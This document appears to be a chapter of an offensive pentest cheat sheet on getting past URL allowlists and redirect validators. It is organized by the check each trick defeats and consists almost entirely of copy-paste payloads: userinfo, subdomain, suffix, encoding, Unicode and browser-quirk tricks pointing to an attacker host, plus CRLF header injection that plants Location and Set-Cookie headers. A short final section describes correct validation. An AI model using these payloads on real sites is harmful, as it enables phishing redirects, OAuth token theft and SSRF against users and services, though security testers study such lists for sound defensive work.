# Allowlist & Validation Bypass

Every bypass here is a **parser discrepancy**: the validator and the browser's URL parser
disagree about where the URL points. The validator reads `https://trusted.com...` and
approves; the browser resolves the *authority* to your host. This file organizes the
permutations by **which check they defeat** so you pick the right family instead of
spraying. Legend: `‹HOST›` your host · `trusted.com` the allowed host · `▸` · `⚑` · `★`.
Full copy-paste list in `06`.

> How to learn the validator cheaply: send one representative from each family in order —
> `//‹HOST›` (B), `https://trusted.com@‹HOST›` (userinfo), `https://trusted.com.‹HOST›`
> (subdomain), `https://‹HOST›/trusted.com` (path), `https://‹HOST›#trusted.com`
> (fragment), `/%2f‹HOST›` (encoding). The first that lands tells you the check's shape.

---

## 1. No host allowlist — just get off-site (scheme/relative-only checks)

The app only tries to force a *relative* redirect (reject `http://`, require a leading
`/`). Break the "relative" assumption.

- **▸ Protocol-relative** — `//‹HOST›` keeps the scheme and treats the rest as host. ★
- **▸ Slash padding** — `///‹HOST›`, `////‹HOST›` for `//`-stripping normalizers.
- **▸ Backslash authority ★** — browsers fold `\`→`/` in special schemes; validators don't:
  `/\‹HOST›`, `\/\/‹HOST›`, `\\‹HOST›`, `//\‹HOST›`, `/\/\‹HOST›`. Enumerate the grid (`06`).
- **▸ Schemed-without-authority** — defeats a "contains `//`" check: `https:‹HOST›`,
  `https:/‹HOST›`, `https:\‹HOST›`.
- **▸ Leading control char** — prefix `%00`–`%20` so an anchored/`startsWith('/')` check
  fails but the browser trims it: `%09//‹HOST›`, `%0d%0a//‹HOST›`, `%20https://‹HOST›`.
- **▸ Encoded slashes/backslashes** — `/%2f‹HOST›`, `/%5c‹HOST›`, through a one-pass decoder.

⚑ A "leading `/` required" check is defeated by `/\‹HOST›` *and* `/%2f‹HOST›` — both start
with `/` yet resolve to an authority.

---

## 2. `startsWith(trusted)` / prefix matching

The validator checks the URL *begins with* the trusted host (or `https://trusted.com`).
Put the trusted host where it's harmless and your host in the authority.

- **▸ Subdomain prefix ★** — `https://trusted.com.‹HOST›/` (you own `‹HOST›`; `trusted.com`
  is just a left label). Register the exact label.
- **▸ No-boundary extension** — `https://trusted.com.evil.‹HOST›`, `https://trusted.com-‹HOST›`,
  `https://trusted.company`, `https://trusted.com.mx` (a different registrable domain you own).
- **▸ Missing-dot concatenation** — `https://trusted.com‹HOST›` when the check forgets the
  label separator.
- ⚑ If the check is `startsWith('https://trusted.com')` *with* a trailing-boundary check,
  fall back to userinfo (§3) or path (§4).

---

## 3. `contains(trusted)` / substring matching — userinfo & authority tricks

The trusted host appears *somewhere* in the URL. Make it appear outside the authority.

- **▸ Userinfo `@` ★** — `https://trusted.com@‹HOST›/`. Everything before `@` is
  credentials; the host is after it.
- **▸ Double-`@`** — `https://trusted.com@‹HOST›@trusted.com/` defeats first/last-`@` splits.
- **▸ Backslash/encoded `@`** — `https://trusted.com\@‹HOST›/`, `...%40‹HOST›/`,
  `...%5c%40‹HOST›/`.
- **▸ Separator-before-`@` grab-bag** (parser-discrepancy; Diverto) — insert `;`, `&`,
  `%23`, `[`, `:`, `?`, space before `@`:
  ```
  https://trusted.com;%40‹HOST›/   https://trusted.com%26%40‹HOST›/   https://trusted.com%23%40‹HOST›/
  https://trusted.com%5B%40‹HOST›/ https://trusted.com:443%23\%40‹HOST›/ https://trusted.com?%40‹HOST›/
  https://trusted.com%20%26%40‹HOST›%23%20%40trusted.com/
  ```
- **▸ Fragment** — `https://‹HOST›#trusted.com` (trusted is a fragment of *your* URL).
- **▸ Query** — `https://‹HOST›?trusted.com` / `https://‹HOST›/?x=trusted.com`.
- **▸ Path** — `https://‹HOST›/trusted.com` / `https://‹HOST›/trusted.com/login`.

---

## 4. `endsWith(trusted)` / suffix matching

The validator checks the URL (or host) *ends with* `trusted.com`.

- **▸ Suffix concatenation ★** — register and use a domain that ends with the string:
  `https://evil-trusted.com/`, `https://eviltrusted.com/`, `https://evil_trusted.com/` (own them).
- **▸ Subdomain of a look-alike** — `https://x.evil-trusted.com/`.
- **▸ Suffix after your host via control/sep chars** (host ends early in the browser, string
  still "ends with" trusted — Diverto):
  ```
  https://‹HOST›%00trusted.com/   https://‹HOST›%20trusted.com/   https://‹HOST›%09trusted.com/
  https://‹HOST›%0d%0atrusted.com/  https://‹HOST›/trusted.com/  https://‹HOST›\trusted.com/
  https://‹HOST›%23trusted.com/   https://‹HOST›%3Ftrusted.com/  https://‹HOST›%26trusted.com/
  https://‹HOST›;https://trusted.com/
  ```

---

## 5. Path-locked targets (host fixed, only path is yours)

The host is forced to `trusted.com` and you control the path — escape to another path or
an open redirect already on that host.

- **▸ Path traversal** — climb to a sensitive/redirecting path:
  ```
  /allowed/../admin        /allowed/..%2fadmin        /allowed/..%5cadmin
  /allowed/..;/admin       /allowed/....//admin       /allowed/%2e%2e%2fadmin
  /allowed/..%252fadmin    (double-encoded)
  ```
- **▸ Chain an on-host open redirect** — if `trusted.com/redirect?url=` exists, your path
  *is* the pivot (this is exactly what powers the OAuth/SSRF chains in `05`).
- **▸ Null-byte suffix strip** — `/allowed/../admin%00` to drop an appended extension.

---

## 6. Regex-based validation

- **▸ Unanchored / missing `$`** — `^https://trusted\.com` with no end-anchor → append your
  host: `https://trusted.com.‹HOST›` or `https://trusted.com@‹HOST›`.
- **▸ Unescaped dot** — `trusted.com` as `trusted.com` in regex matches `trustedXcom`; use a
  look-alike `trustedacom` you own, or a real alt-dot host.
- **▸ Multiline without `DOTALL`/`$`-anchor ★** — a newline or Unicode line/paragraph
  separator defeats the match while the browser keeps one host:
  ```
  ‹HOST›%0Atrusted.com     ‹HOST› trusted.com     ‹HOST› trusted.com
  ```
- **▸ Case-insensitive gaps** — `HtTpS://TRUSTED.com@‹HOST›` when the regex is case-sensitive.

---

## 7. Encoding layers

- **▸ Single-encode the separators** — `/%2f‹HOST›` (`//`), `/%5c‹HOST›` (`/\`),
  `%2540‹HOST›` (`@`).
- **▸ Double-encode ★** — proxy decodes once, app once: `%252f%252f‹HOST›`, `%255c%255c‹HOST›`.
- **▸ Triple-encode** — for multi-hop decoders: `%25252f%25252f‹HOST›`.
- **▸ Mixed encode** — encode only the byte the filter keys on: `https://trusted.com%40‹HOST›`.
- **▸ Whole-host percent-encoding** — hide `trusted`/`http` keywords:
  `https://%65%78%61%6d%70%6c%65%2e%63%6f%6d`.

---

## 8. Unicode & normalization

- **▸ Alternate dots ★** — `evil。com` (`%E3%80%82`), fullwidth `%EF%BC%8E`, one-dot leader
  `%E2%80%A4`, halfwidth ideographic `%EF%BD%A1` — all become a real label boundary:
  `https://trusted.com%E3%80%82‹HOST›/`.
- **▸ Alternate separators** — Unicode `@ # & : / \ ?` variants that normalize to ASCII in
  the browser but not the filter:
  ```
  @ → %EF%BC%A0 %EF%B9%AB      # → %EF%BC%83 %EF%B9%9F      / → %EF%BC%8F %E2%88%95
  : → %EF%BC%9A %EF%B8%B0      \ → %EF%BC%BC %EF%B9%A8      ? → %EF%BC%9F
  https://trusted.com%EF%BC%A0‹HOST›/        https://‹HOST›%EF%BC%83trusted.com/
  ```
- **▸ Invisible / zero-width chars** — break a keyword or host match; they normalize away:
  zero-width space `%E2%80%8B`, word joiner `%E2%81%A0`/`&NoBreak;`, soft hyphen
  `%C2%AD`/`&shy;`. `https://trus%C2%ADted.com@‹HOST›/`.
- **▸ Alternate spaces** — `%C2%A0`, `%E2%80%80`…`%E2%80%8A`, `%E3%80%80` as a scheme-prefix
  trim: `%C2%A0https://‹HOST›/`.
- **▸ IDN homograph / punycode** — a `xn--` or Cyrillic/Greek look-alike domain you control.
- **▸ Null byte** — `%00` to truncate the validator's view: `https://‹HOST›%00.trusted.com/`.

---

## 9. Browser-specific authority quirks

Some labels are tolerated by one browser's host parser (from the Diverto cross-browser
set) — useful when your victim's browser is known.
- **All (Chrome/Safari/FF):** `https://trusted.com.-.‹HOST›/`, `https://trusted.com._.‹HOST›/`.
- **Safari-only:** `.,.` `.;.` `.!.` `.(.` `.).` `.{.` `.}.` `.*.` `.&.` ``.`.`` `.=.` `.~.` `.$.`
  between labels — `https://trusted.com.;.‹HOST›/`.
- **Mozilla-only:** `.+.` `.$.` — `https://trusted.com.+.‹HOST›/`.

---

## 10. CRLF → `Location` header injection (create your own redirect)

When no redirect param is validated but a reflected value lands in a response header,
inject `%0d%0a` to write a `Location:`/`Refresh:` header yourself — an open redirect (and
header/cookie injection) with no redirect feature at all.
```
?p=%0d%0aLocation:https://‹HOST›/
?p=%0d%0aRefresh:0;url=https://‹HOST›/
?lang=en%0d%0aSet-Cookie:session=‹attacker›%0d%0aLocation:https://‹HOST›/
```
⚑ Modern servers reject raw CR/LF in headers; try `%0d%0a`, `%0a`, `%E5%98%8A%E5%98%8D`
(unicode CRLF that some servers normalize), and double-encoding. Cross-reference the
`request-smuggling`/response-splitting surface.

---

## Validation that actually holds (so you know when to stop)

A correct validator **parses** the URL and compares the **host** (not a substring) against
an exact allowlist, or **only accepts a relative path** that begins with a single `/`
*and* is not `//`/`/\`/a scheme. If the app does that and resolves against a fixed origin,
the host-confusion families above won't move it — pivot to CRLF (§10), parameter pollution
(`03` E1), method/transport differences (`03` E2), or a different parameter.
